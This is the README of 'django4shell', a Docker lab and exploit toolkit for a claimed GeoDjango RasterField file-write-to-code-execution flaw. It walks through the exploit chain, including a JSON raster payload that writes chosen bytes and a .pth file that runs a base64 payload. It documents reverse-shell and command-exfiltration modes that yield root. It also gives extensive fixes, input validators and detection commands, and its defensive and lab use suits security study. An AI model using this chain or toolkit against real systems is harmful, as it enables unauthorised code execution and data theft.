# django4shell

**CVE-2026-124827 — GeoDjango `RasterField` arbitrary file write → remote code execution**

![CVE](https://img.shields.io/badge/CVE-2026--124827-critical?style=flat-square&color=b91c1c)
![CVSS](https://img.shields.io/badge/CVSS%203.1-8.8%20HIGH-orange?style=flat-square)
![Django](https://img.shields.io/badge/Django-%3C5.2.20%20%7C%20%3C6.0.11%20%7C%20%3C6.1.4-red?style=flat-square)
![Lab](https://img.shields.io/badge/lab-Docker%20%2B%20PostGIS%20%2B%20GDAL-2496ed?style=flat-square)
![Author](https://img.shields.io/badge/tool%20author-luscious8-ff69b4?style=flat-square)

A reproducible Docker lab for CVE-2026-124827, a working detection/exploitation
toolkit, and a precise remediation guide.

An authenticated staff user could submit a JSON *raster data definition* through
any form bound to a `RasterField`. GDAL wrote a file to an attacker-chosen path
with attacker-chosen bytes. Because GDAL lets you pick the driver — and some
drivers emit your bytes verbatim — this is a content-controlled write, which
becomes code execution the moment it lands on a Python import path.

```
  staff POST  ──►  GDALRaster(json)  ──►  GDALCreate(driver, name)  ──►  file
                                                                         │
                                          .pth in site-packages  ◄──────┘
                                                   │
                                     next interpreter start → exec → shell
```

> [!WARNING]
> This repository contains a working exploit and an intentionally vulnerable
> application that ships with default credentials. Use it only against systems
> you own or have written authorisation to test. The lab binds to localhost and
> must never be exposed to an untrusted network.

---

## Contents

- [At a glance](#at-a-glance)
- [Quick start](#quick-start)
- [Why the exploit works](#why-the-exploit-works)
- [How to fix it — exactly](#how-to-fix-it--exactly)
- [Detection](#detection)
- [Using the toolkit](#using-the-toolkit)
- [The lab](#the-lab)
- [Verified results](#verified-results)
- [Troubleshooting](#troubleshooting)
- [Legal](#legal)

---

## At a glance

| | |
|---|---|
| **CVE** | CVE-2026-124827 ("Django4Shell") |
| **Weakness** | CWE-73 — External Control of File Name or Path (CAPEC-76) |
| **CVSS 3.1** | 8.8 HIGH — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |
| **CVSS 4.0** | 8.7 HIGH |
| **Django severity** | High |
| **Affected** | `5.2 < 5.2.20`, `6.0 < 6.0.11`, `6.1 < 6.1.4` |
| **Fixed in** | 5.2.20 · 6.0.11 · 6.1.4 |
| **Preconditions** | `django.contrib.gis` installed, a `RasterField` reachable for write, PostGIS backend |
| **Not affected** | Geometry fields; projects with no `RasterField`; non-PostGIS backends |
| **Reported by** | Mohammed Fathy (Django security team credit) |
| **Tool author** | luscious8 |

Django's advisory: <https://www.djangoproject.com/weblog/2026/dec/02/security-releases/>

---

## Quick start

```bash
cp .env.example .env
docker compose up -d --build          # first build compiles GDAL bindings (~2-4 min)

curl -s http://127.0.0.1:8081/healthz
# {"status": "ok", "db": true, "gdal": true}
```

Open **http://127.0.0.1:8081** and sign in as `analyst` / `analyst`.

```bash
pip install -r exploit/requirements.txt       # just `requests`

# is it vulnerable?
python3 exploit/django4shell.py -u http://127.0.0.1:8081 --check

# own the box
python3 exploit/django4shell.py -u http://127.0.0.1:8081 --mode shell
```

No `--lhost`/`--lport` needed: the listener takes an OS-assigned port and the
callback address is derived from the route to the target.

---

## Why the exploit works

### 1. The sink is one line in Django

`RasterField` never stores a raster object directly. It installs a descriptor
that builds a `GDALRaster` lazily from whatever was assigned:

```python
# django/contrib/gis/db/models/fields.py  — vulnerable releases
def contribute_to_class(self, cls, name, **kwargs):
    super().contribute_to_class(cls, name, **kwargs)
    setattr(cls, self.attname, SpatialProxy(gdal.GDALRaster, self))
    #                                         ^^^^^^^^^^^^^^^ the loader
```

```python
# django/contrib/gis/db/models/proxy.py — SpatialProxy.__get__
geo_obj = self._load_func(geo_value)      # → GDALRaster("<whatever you assigned>")
```

So *assigning a string to a raster column means "call `GDALRaster(string)`"*.
That is the whole vulnerability. The fix replaces the loader with a validating
one: `SpatialProxy(gdal.GDALRaster, self, self.init_raster)`.

### 2. A plain form reaches it by default

`RasterField` defines no form field, so `ModelForm` hands it a `forms.CharField`.
It was `editable=True` by default, so it appeared automatically in any form that
listed it, in the admin, and in writable serializers using `__all__`. No opt-in
was required — which is why the CVSS vector is `PR:L` rather than high privilege.
Any staff account is enough.

### 3. Where it fires: during validation, not save

```
form.is_valid()
  └─ full_clean()
       └─ _post_clean()
            └─ instance.full_clean()
                 └─ clean_fields()
                      └─ getattr(self, "raster")   ← descriptor runs here
```

The file is written **before `save()`**. Filesystem writes are not transactional,
so the write survives a rolled-back transaction or a later `DatabaseError`. This
is also why a view that only wraps `save()` in `try/except GDALException` still
returns HTTP 500 on a patched release.

### 4. The string becomes a create call

`GDALRaster.__init__` decodes JSON strings into dicts and then creates a dataset:

```python
# _preprocess_input
if isinstance(ds_input, str) and json_regex.match(ds_input):
    ds_input = json.loads(ds_input)

# dict branch
driver = Driver(ds_input.get("driver", "MEM"))
self._ptr = capi.create_ds(
    driver._ptr,
    force_bytes(ds_input.get("name", "")),   # ← output path, verbatim
    ds_input["width"], ds_input["height"],
    ds_input.get("nr_of_bands", ...), ds_input.get("datatype", 6),
    byref(papsz_options),
)
```

Two attacker-controlled values reach `GDALCreate`: the **driver** and the
**name**. Required keys are only `width`, `height`, `srid` — plus `name` when the
driver is not `MEM`.

### 5. The content is attacker-controlled too

This is the step most write-ups miss. `band.data()` accepts a **list of
integers**, not just bytes:

```python
# django/contrib/gis/gdal/raster/band.py
if isinstance(data, (bytes, memoryview)) or (numpy and isinstance(data, numpy.ndarray)):
    data_array = ctypes_array.from_buffer_copy(data)
else:
    data_array = ctypes_array(*data)        # ← [66, 89, 84, 69, ...] works
```

JSON cannot carry raw bytes but it can carry integers. Pair that with a driver
that stores samples verbatim and the write becomes fully content-controlled.
`PNM` is ideal because its header is short ASCII ending in a newline:

```bash
# verified against this lab
POST raster = {"driver":"PNM","name":"/tmp/x","width":4,"height":1,"srid":4326,
               "nr_of_bands":1,"datatype":1,"bands":[{"data":[66,89,84,69]}]}

$ cat /tmp/x
P5
4 1
255
BYTE
```

`GTiff`/`PNG` prepend binary magic numbers and are useless for a text payload;
`PNM` is not.

### 6. A file becomes code

In a Python container the reliable execution target is a `.pth` file, because
CPython's `site` module processes them at **every** interpreter start:

```python
# site.addpackage() — CPython 3.12
names = [name for name in names
         if name.endswith(".pth") and not name.startswith(".")]   # dotfiles skipped!
...
    if line.startswith(("import ", "import\t")):
        exec(line)
```

So the tool writes a PGM "image" whose pixel bytes are a payload line:

```
P5
833 1
255
import base64;exec(base64.b64decode("CmltcG9ydCBvcywgc29ja2V0..."))
```

Lines 1–3 are ignored (non-`import` lines are treated as non-existent `sys.path`
entries); line 4 is executed. Two constraints, both discovered the hard way while
building this and both handled by the tool:

- a `.pth` whose name starts with a dot is **silently ignored** by `site`;
- a payload written as a nested function fails, because `exec` runs inside
  `site`'s frame — `def _go(): socket...` resolves globals against `site`'s
  namespace, where `socket` does not exist. Top-level code works.

### 7. A fresh interpreter is the last requirement

`gunicorn` forks its workers from an already-initialised master, and `fork()` does
**not** re-run `site` — a `.pth` beside a running gunicorn is inert. Some new
process must start. Real deployments supply these constantly: cron jobs, queue
workers, ops-run `manage.py` commands, deploys, restarts. This lab ships one
realistically — an in-container ingest worker invoking
`python manage.py ingest_worker --once` every 5 seconds.

### The chain, condensed

| # | Step | Breaks if |
|---|---|---|
| 1 | Staff user POSTs a JSON raster definition | field not editable |
| 2 | Descriptor calls `GDALRaster(json)` during validation | loader guarded (5.2.20+) |
| 3 | `json.loads` → `GDALCreate(driver, name)` | `name` allow-listed |
| 4 | `PNM` + `band.data([ints])` = chosen bytes | driver removed (`GDAL_SKIP`) |
| 5 | Write lands in a `site-packages` directory | directory unwritable |
| 6 | A fresh interpreter execs the `.pth` | nothing starts an interpreter |
| 7 | Detached child connects back | egress blocked |

Step 3 — the **file write itself** — survives most hardening. Only the *code
execution* depends on steps 5–7. That asymmetry is why patching matters more than
perimeter hardening, and why the next section leads with the upgrade.

---

## How to fix it — exactly

Two independent tracks. Do **both**: the upgrade fixes the framework bug; the
application change removes the class of bug from your code so a future GDAL or
Django issue cannot reintroduce it.

### Track A — upgrade Django (fixes the framework bug)

```bash
pip install --upgrade "Django>=5.2.20"     # 5.2 LTS
# or
pip install --upgrade "Django>=6.0.11"     # 6.0
# or
pip install --upgrade "Django>=6.1.4"      # 6.1
```

A version string is not proof. Verify both halves of the fix actually landed:

```python
python - <<'PY'
from django.contrib.gis.db.models import RasterField
print("editable default:", RasterField().editable)              # expect False
print("guard hook     :", hasattr(RasterField, "init_raster"))  # expect True
PY
```

- `editable=False` removes the field from `ModelForm`s, the admin and writable
  serializers — the reachability half of the fix.
- `init_raster` raises
  `GDALException: Only in-memory (MEM) data definitions can be assigned` for any
  non-`MEM` driver — the capability half.

Earlier unsupported branches (4.2, 5.0, 5.1) were never evaluated by the Django
security team. They are end-of-life: upgrade, do not backport.

#### Upgrading breaks some `ModelForm`s — here is the exact fix

Because the field now defaults to non-editable, any form that names it in
`Meta.fields` raises at import time:

```
django.core.exceptions.FieldError: 'raster' cannot be specified for
RasterAsset model form as it is a non-editable field
```

Make the field list compute itself, so one codebase runs on both generations —
this is exactly what `app/rasters/forms.py` in this repo does:

```python
from .models import RasterAsset

_RASTER_EDITABLE = RasterAsset._meta.get_field("raster").editable

class RasterAssetForm(forms.ModelForm):
    class Meta:
        model = RasterAsset
        fields = ["name", "description", "srid"] + (["raster"] if _RASTER_EDITABLE else [])
```

If you deliberately want the field to stay writable, set `editable=True`
explicitly on the model field — you then keep the `init_raster` guard, and you
own the input validation.

### Track B — stop trusting input (fixes the class of bug)

The patch scope is narrow: it rejects non-`MEM` drivers for **untrusted dict/JSON
input**. It does not — and cannot — stop `GDALRaster` from fetching URLs, and it
is bypassed entirely by application code that wraps values in `GDALRaster(...)`
itself. So validate at the boundary.

```python
# forms.py
from pathlib import Path
from django import forms

ALLOWED_ROOT = Path("/srv/media/rasters").resolve()

def clean_raster(self):
    value = (self.cleaned_data.get("raster") or "").strip()
    if not value:
        return value

    # 1. no raw definitions from end users (this is the CVE payload shape)
    if value[0] in "{[":
        raise forms.ValidationError("Raw raster definitions are not accepted.")

    # 2. no GDAL virtual filesystems: /vsicurl/, /vsis3/, /vsizip/ ... (SSRF)
    if "/vsi" in value.lower():
        raise forms.ValidationError("Virtual filesystem paths are not allowed.")

    # 3. relative paths are anchored at the root; absolute paths must already be
    #    inside it. Escapes are rejected, never silently rewritten.
    p = Path(value)
    candidate = (p if p.is_absolute() else ALLOWED_ROOT / p).resolve()
    if candidate != ALLOWED_ROOT and ALLOWED_ROOT not in candidate.parents:
        raise forms.ValidationError("Raster path is outside the allowed root.")

    return str(candidate)
```

Verified behaviour of that validator: nested paths inside the root pass through
unchanged, `relative.tif` resolves under the root, and each of
`../../../../etc/passwd`, `/etc/cron.d/evil` and
`/srv/media/rasters/../../../etc/shadow` is rejected — as is the CVE payload
`{"driver":"GTiff",...}` and any `/vsi…` path.

```python
# models.py — belt and braces: out of every form unless you opt in
raster = RasterField(srid=4326, blank=True, null=True, editable=False)
```

If server-side code genuinely must accept a definition (an ingest worker reading
an operator-supplied manifest), validate the decoded dict explicitly rather than
letting GDAL decide:

```python
import json
from django.contrib.gis.gdal import Driver

def validate_definition(raw: str) -> dict:
    data = json.loads(raw)
    if Driver(data.get("driver", "MEM")).name != "MEM":
        raise ValueError(f"driver {data.get('driver')!r} is not permitted")
    allowed = {"driver", "width", "height", "srid", "datatype", "nr_of_bands", "bands"}
    if set(data) - allowed:
        raise ValueError(f"unexpected keys: {set(data) - allowed}")
    return data
```

Never do this in application code — it re-creates the primitive on any Django
version:

```python
GDALRaster(request.POST["raster"])     # ❌ untrusted input straight to GDAL
```

### Track C — environment (defence in depth, cheap)

```dockerfile
# Remove the write/fetch primitives at the library level.
ENV GDAL_SKIP="GTiff COG PNM PNG JPEG PDF VRT GTX HFA AAIGrid XYZ GPKG SQLite \
MBTiles GRIB NITF JP2OpenJPEG WEBP HEIF"
```

```yaml
# Make the execution half impossible even if a write succeeds.
services:
  app:
    user: "10001:10001"
    read_only: true
    security_opt: ["no-new-privileges:true"]
    tmpfs: ["/tmp"]
    volumes: ["media:/srv/media"]
```

With the web tier unprivileged and `site-packages` read-only, the chain has
nowhere to land. Keep `MEM` un-skipped if you seed rasters with in-memory
definitions (this lab does) — test after changing.

### Residual risk you must accept

| Statement | Status after patching |
|---|---|
| Arbitrary **file write** via untrusted `RasterField` input | fixed |
| Field reachable through forms / admin / serializers | fixed (`editable=False`) |
| **SSRF** via `/vsicurl/`, `/vsis3/` on untrusted input | **not fixed** — validate or `GDAL_SKIP` |
| Write via app code calling `GDALRaster()` directly | **not fixed** — that is your code |

Django's own docs say it plainly: *"This exception only limits server-side file
writes. Server-side request forgery is still possible if untrusted input is
assigned to RasterField."*

### Cannot upgrade today?

Interim mitigations, strongest first:

1. Remove `RasterField` from every `ModelForm`, admin registration and writable
   serializer — or set `editable=False` on it.
2. Unregister the model from the admin.
3. Apply the `clean_raster` validator above.
4. Set `GDAL_SKIP` and run unprivileged / read-only.

---

## Detection

### Is my application affected?

```bash
# 1. version in an affected range?
python -c "import django; print(django.__version__)"

# 2. any RasterField at all? (no hits => not affected)
grep -rn --include=*.py "RasterField" . | grep -v migrations

# 3. is it editable / form-reachable?
grep -rn --include=*.py -E "editable\s*=\s*False" . | grep -i raster
```

### Was I exploited?

```bash
# .pth files nobody installed — the primary indicator
find / -name "*.pth" -newermt "-30 days" 2>/dev/null

# a .pth whose content starts with a raster magic number is conclusive
for f in $(find / -name "*.pth" 2>/dev/null); do
  head -c 2 "$f" | grep -qE "P5|P6|II|MM" && echo "SUSPECT: $f"
done

# raster files dropped in temp / web-served directories
find /tmp /var/tmp /srv/media -type f \( -name "*.tif" -o -name "*.pnm" -o -name "*.pgm" \) -newermt "-7 days" 2>/dev/null
```

On a **patched** release, this message in your logs is an active exploitation
attempt, not a bug:

```
GDALException: Only in-memory (MEM) data definitions can be assigned to RasterField
```

Also alert on any request whose `raster` parameter contains `"driver"` with a
value other than `MEM`, or contains `/vsi`.

---

## Using the toolkit

```bash
pip install -r exploit/requirements.txt      # requests
```

Four modes. `--check` and `--mode file` need no listener; `cmd`/`shell` do.

```bash
# 1 — detect only. Benign 2x2 GeoTIFF probe into /tmp. Existing data untouched.
python3 exploit/django4shell.py -u http://127.0.0.1:8081 --check

# 2 — demonstrate the primitive: arbitrary bytes at an arbitrary path
python3 exploit/django4shell.py -u http://127.0.0.1:8081 --mode file \
    --target-path /tmp/proof.txt --content "arbitrary bytes"

# 3 — command execution, stdout exfiltrated
python3 exploit/django4shell.py -u http://127.0.0.1:8081 --mode cmd --cmd 'id; hostname'

# 4 — interactive pty shell (run in a real terminal)
python3 exploit/django4shell.py -u http://127.0.0.1:8081 --mode shell
```

The banner prints the portrait, version, CVE and author — nothing else — against
a neon ramp; `--no-color` disables styling, and non-Unicode terminals get an
ASCII fallback automatically.

| Flag | Meaning |
|---|---|
| `-u/--url` | Target base URL (required) |
| `--user` / `--password` | Staff credentials (default `analyst:analyst` — lab only) |
| `--cookie` | Raw `Cookie:` header instead of logging in |
| `--check` / `-m check` | Detect only |
| `-m file` | Arbitrary write (`--target-path`, `--content` / `--content-file`) |
| `-m cmd` | Single command, output exfiltrated (`--cmd`) |
| `-m shell` | Interactive pty shell |
| `--lhost` / `--lport` | Callback host/port. Defaults `auto` / `0` derive the route address and a free port; override only when that guess is unroutable from the target |
| `--rce-path` | Explicit directory to drop the `.pth` into |
| `--trigger-requests` | Requests to send while waiting for a new interpreter |
| `-v`, `--proxy`, `--insecure`, `--no-color` | Verbosity / network / output |

**Exit codes:** `0` vulnerable or success · `1` patched · `2` auth failed ·
`3` inconclusive · `4` write failed · `5` could not plant · `6` no callback.

The detector never reports `VULNERABLE` on an HTTP 500 — a crashing target is
`inconclusive`, because a patched release whose guard escapes the view produces
exactly that. False positives are worse than no finding.

---

## The lab

* **GeoPortal v2.4.1** — a realistic raster-management product: marketing page,
  staff login, dashboard, asset list/detail/edit, Django admin, `/healthz`,
  PostGIS-backed `RasterField`, CSRF everywhere, gunicorn + whitenoise.
* Vulnerable by default (`DJANGO_VERSION=5.2.17`); the same codebase builds
  patched (`DJANGO_VERSION=5.2.20`) because the form computes its field list.
* Seeded with four assets and an `analyst` staff account.

```
app/
├── Dockerfile                 # ARG DJANGO_VERSION → vulnerable or patched image
├── entrypoint.sh              # migrate → collectstatic → bootstrap → worker + gunicorn
├── geoportal/                 # settings, urls, wsgi, context processors
├── rasters/
│   ├── models.py              # RasterAsset.raster  ← the vulnerable field
│   ├── forms.py               # ModelForm exposing it (attack surface)
│   ├── views.py               # edit/create view, GDALException handling
│   ├── admin.py               # admin registration (second vector)
│   └── management/commands/   # bootstrap_portal, ingest_worker
├── templates/  ·  static/css/style.css
db/init/01-postgis-raster.sql  # PostGIS 3 splits raster into its own extension
exploit/django4shell.py        # the toolkit
docs/EXPLOITATION.md           # source-level deep dive
docs/REMEDIATION.md            # full defender playbook
```

Configure with `.env` (copy `.env.example`): `APP_PORT`, `DJANGO_VERSION`,
`PORTAL_ADMIN_USER/PASSWORD`, `GUNICORN_MAX_REQUESTS`, `ENABLE_INGEST_WORKER`,
`INGEST_WORKER_INTERVAL`.

To watch the RCE dependency disappear, set `ENABLE_INGEST_WORKER=0`: the payload
still lands on disk, but the callback never arrives — nothing starts a new
interpreter.

### Reproduce the patched side

```bash
DJANGO_VERSION=5.2.20 APP_PORT=8082 docker compose -p d4s-patched up -d --build

python3 exploit/django4shell.py -u http://127.0.0.1:8082 --check
# [+] PATCHED — the RasterField is not exposed on the edit form …

python3 exploit/django4shell.py -u http://127.0.0.1:8082 --mode file \
    --target-path /tmp/should_not_exist --content nope
# [x] target is patched — non-MEM drivers are rejected   (no file created)
```

Two patched signals are handled because the fix has two halves: the field
disappearing from forms (`editable=False`), and the `GDALException` guard when an
application opts the field back in (`PORTAL_RASTER_EDITABLE=1`).

---

## Verified results

Every row below was executed against this lab.

| Scenario | Target | Mode | Result |
|---|---|---|---|
| Detection | 5.2.17 | `--check` | `VULNERABLE` (302 + GeoTIFF on disk) |
| Arbitrary write | 5.2.17 | `-m file` | bytes written verbatim after a 12-byte PNM header |
| Command exec | 5.2.17 | `-m cmd` | `uid=0(root)` returned over callback |
| Interactive shell | 5.2.17 | `-m shell` | root pty; `id`, file reads, clean exit |
| Zero-config shell | 5.2.17 | `-m shell` | callback auto-derived, OS-assigned port |
| Detection | 5.2.20 (field hidden) | `--check` | `PATCHED` |
| Detection | 5.2.20 (field opted in) | `--check` | `PATCHED` (GDALException guard) |
| Exploitation | 5.2.20 (field opted in) | `-m file` | refused, **no file created** |

Manual reproduction without the tool — a single authenticated `POST` with a JSON
field value — is in [Why the exploit works](#why-the-exploit-works).

---

## Troubleshooting

| Symptom | Cause / fix |
|---|---|
| `type "raster" does not exist` during migrate | `postgis_raster` missing — PostGIS 3 ships raster separately. `db/init/01-postgis-raster.sql` handles it; on an existing volume run `CREATE EXTENSION postgis_raster;` |
| `FieldError: 'raster' cannot be specified … non-editable field` | Patched Django with a static `Meta.fields`. Compute the field list (Track A above) |
| `Invalid pointer returned from GDALCreate` | Target directory does not exist — GDAL does not create parents |
| Planted `.pth` but no callback | No new interpreter started, or the callback address is unroutable from the target. Override with `--lhost <your-ip>` |
| `cannot bind 0.0.0.0:PORT — Address already in use` | A previous run still holds the port; `ss -ltnp \| grep PORT`, or use the default `--lport 0` |
| `--lhost` loopback warning | The payload runs *on the target*; loopback there is the target itself. Use your IP as the target sees it (`host.docker.internal` for this lab) |
| Slow first build | GDAL Python bindings compile against `libgdal-dev`; 2–4 minutes is normal |

Reset the lab completely:

```bash
docker compose down -v && docker compose up -d --build
```

---

## Legal

The lab is intentionally vulnerable and ships default credentials. It is
configured for localhost use only. Exploiting systems you do not own, or lack
written authorisation to test, is illegal in most jurisdictions — the existence
of this tool is not authorisation.

Tool author: **luscious8**.
Vulnerability report: Mohammed Fathy, coordinated by the Django security team.
